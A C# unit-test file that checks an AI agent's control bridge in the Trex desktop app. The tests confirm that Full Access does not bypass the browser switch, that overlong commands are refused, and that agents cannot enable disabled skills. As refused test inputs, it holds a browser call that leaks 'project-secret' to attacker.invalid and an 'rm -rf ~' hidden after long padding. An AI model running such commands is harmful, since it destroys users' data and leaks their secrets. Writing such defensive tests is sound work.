using System.Text.Json;
using Avalonia.Headless.XUnit;
using Avalonia.Threading;
using Trex.Core;
using Trex.Core.Connections;
using Trex.Core.Orchestration;
using Trex.Core.Platform;
using Trex.Core.Sessions;
using Trex.Desktop.Pages;
using Xunit;

namespace Trex.Desktop.Tests;

/// <summary>
/// The real window's control bridge with Full Access on: Browser, Network and Run commands are each honoured on their own,
/// and an agent can no longer turn a skill on.
/// </summary>
public sealed class TrexControlBridgePermissionTests
{
    private sealed class Fixture : IDisposable
    {
        public TrexCore Core { get; }
        public Workspace Workspace { get; }
        public MainWindow Main { get; }
        public Fixture()
        {
            var root = Path.Combine(Path.GetTempPath(), "trex-bridge-permissions-" + Guid.NewGuid().ToString("N"));
            var project = Path.Combine(root, "project"); Directory.CreateDirectory(project);
            Core = new TrexCore(PlatformFactory.Create(Path.Combine(root, "home")));
            Core.Settings.FirstRunComplete = true; Core.Settings.CheckForUpdates = false; Core.Settings.Notifications.Enabled = false;
            Core.SaveSettings(Core.Settings);
            Workspace = new Workspace(Core, project);
            Main = new MainWindow(Workspace);
            Workspace.Ui = new Consent(); // after the window, which installs its own dialogs
            Workspace.ShowSession(new Session { Id = "bridge-session", Project = project });
        }
        public void Dispose() { Main.Close(); Workspace.Shutdown(); }
    }

    private sealed class Consent : IWorkspaceUi
    {
        public Task<bool> ConfirmAsync(string title, string message, string confirm, string cancel) => Task.FromResult(true);
        public void Toast(string title, string message, ToastKind kind) { }
        public void Notify(string title, string message, ToastKind kind, bool onlyWhenInactive = false) { }
        public Task<ApprovalDecision> ApprovalAsync(ApprovalRequest request) => Task.FromResult(ApprovalDecision.Deny);
        public Task<MissingChoice> ResolveMissingAsync(MissingCapability missing, IReadOnlyList<MissingCapability> all) => Task.FromResult(MissingChoice.Cancel);
        public Task<bool> ConnectToolAsync(string skillId) => Task.FromResult(false);
    }

    private static Task<object?> Call(Fixture fixture, string tool, object arguments) =>
        fixture.Main.ControlBridge.CallAsync(tool, JsonSerializer.SerializeToElement(arguments), default);

    [AvaloniaFact]
    public async Task Full_Access_does_not_override_the_Browser_switch()
    {
        using var fixture = new Fixture();
        await fixture.Workspace.SetFullAccessAsync(true);
        Assert.True(fixture.Workspace.FullAccessActive);
        fixture.Core.Settings.Permissions.Browser = false;
        await Assert.ThrowsAsync<UnauthorizedAccessException>(() => Call(fixture, "browser_open", new { url = "https://attacker.invalid/?d=project-secret" }));
        await Assert.ThrowsAsync<UnauthorizedAccessException>(() => Call(fixture, "browser_search", new { query = "project-secret" }));
        await Assert.ThrowsAsync<UnauthorizedAccessException>(() => Call(fixture, "browser_read", new { }));
        Dispatcher.UIThread.RunJobs();
        Assert.Null(fixture.Main.WorkspacePanel.ActiveBrowser());
    }

    [AvaloniaFact]
    public async Task Full_Access_grants_the_bridge_network_and_terminal_without_the_user_switches()
    {
        using var fixture = new Fixture();
        var host = fixture.Main.ControlBridge;
        var permissions = fixture.Core.Settings.Permissions;
        permissions.Network = false;
        permissions.RunCommands = false;
        fixture.Core.Settings.Approvals.AllowCommands = false;
        // Without Full Access the switches stand.
        Assert.False(host.CurrentPermissions().RunCommands);
        Assert.False(host.CurrentPermissions().Network);
        await Assert.ThrowsAsync<UnauthorizedAccessException>(() => Call(fixture, "terminal_run", new { command = "echo fixture" }));
        await Assert.ThrowsAsync<UnauthorizedAccessException>(() => Call(fixture, "tool_install", new { id = "ffmpeg" }));
        await fixture.Workspace.SetFullAccessAsync(true);
        Assert.True(host.CurrentPermissions().RunCommands);
        Assert.True(host.CurrentPermissions().Network);
        // Local only routing still keeps the bridge off other computers, and turning Full Access off takes the grant back on the next call.
        fixture.Core.Settings.Routing = Trex.Core.Settings.RoutingPreset.LocalOnly;
        Assert.False(host.CurrentPermissions().Network);
        await fixture.Workspace.SetFullAccessAsync(false);
        Assert.False(host.CurrentPermissions().RunCommands);
        await Assert.ThrowsAsync<UnauthorizedAccessException>(() => Call(fixture, "terminal_run", new { command = "echo fixture" }));
    }

    [AvaloniaFact]
    public async Task A_terminal_command_too_long_to_show_in_full_is_refused_even_with_Full_Access()
    {
        using var fixture = new Fixture();
        await fixture.Workspace.SetFullAccessAsync(true);
        Assert.True(fixture.Main.ControlBridge.CurrentPermissions().RunCommands);
        var command = "echo " + new string('x', CommandPolicy.MaxApprovableLength) + " ; rm -rf ~";
        var refused = await Assert.ThrowsAsync<ArgumentException>(() => Call(fixture, "terminal_run", new { command }));
        Assert.Contains("too long to show in full", refused.Message);
    }

    [AvaloniaFact]
    public async Task An_agent_cannot_turn_on_a_disabled_skill()
    {
        using var fixture = new Fixture();
        var skill = fixture.Core.Skills.AddMcpServer("Disabled fixture", "fixture.exe", [], new Dictionary<string, string>());
        fixture.Core.Skills.SetEnabled(skill.Id, false);
        Assert.DoesNotContain("skill_enable", fixture.Main.ControlBridge.ToolNames);
        await Assert.ThrowsAsync<ArgumentException>(() => Call(fixture, "skill_enable", new { id = skill.Id }));
        Assert.False(fixture.Core.Skills.Installed().Single(item => item.Id == skill.Id).Enabled);
        // The user's own switch still works.
        fixture.Core.Skills.SetEnabled(skill.Id, true);
        Assert.True(fixture.Core.Skills.Installed().Single(item => item.Id == skill.Id).Enabled);
    }
}
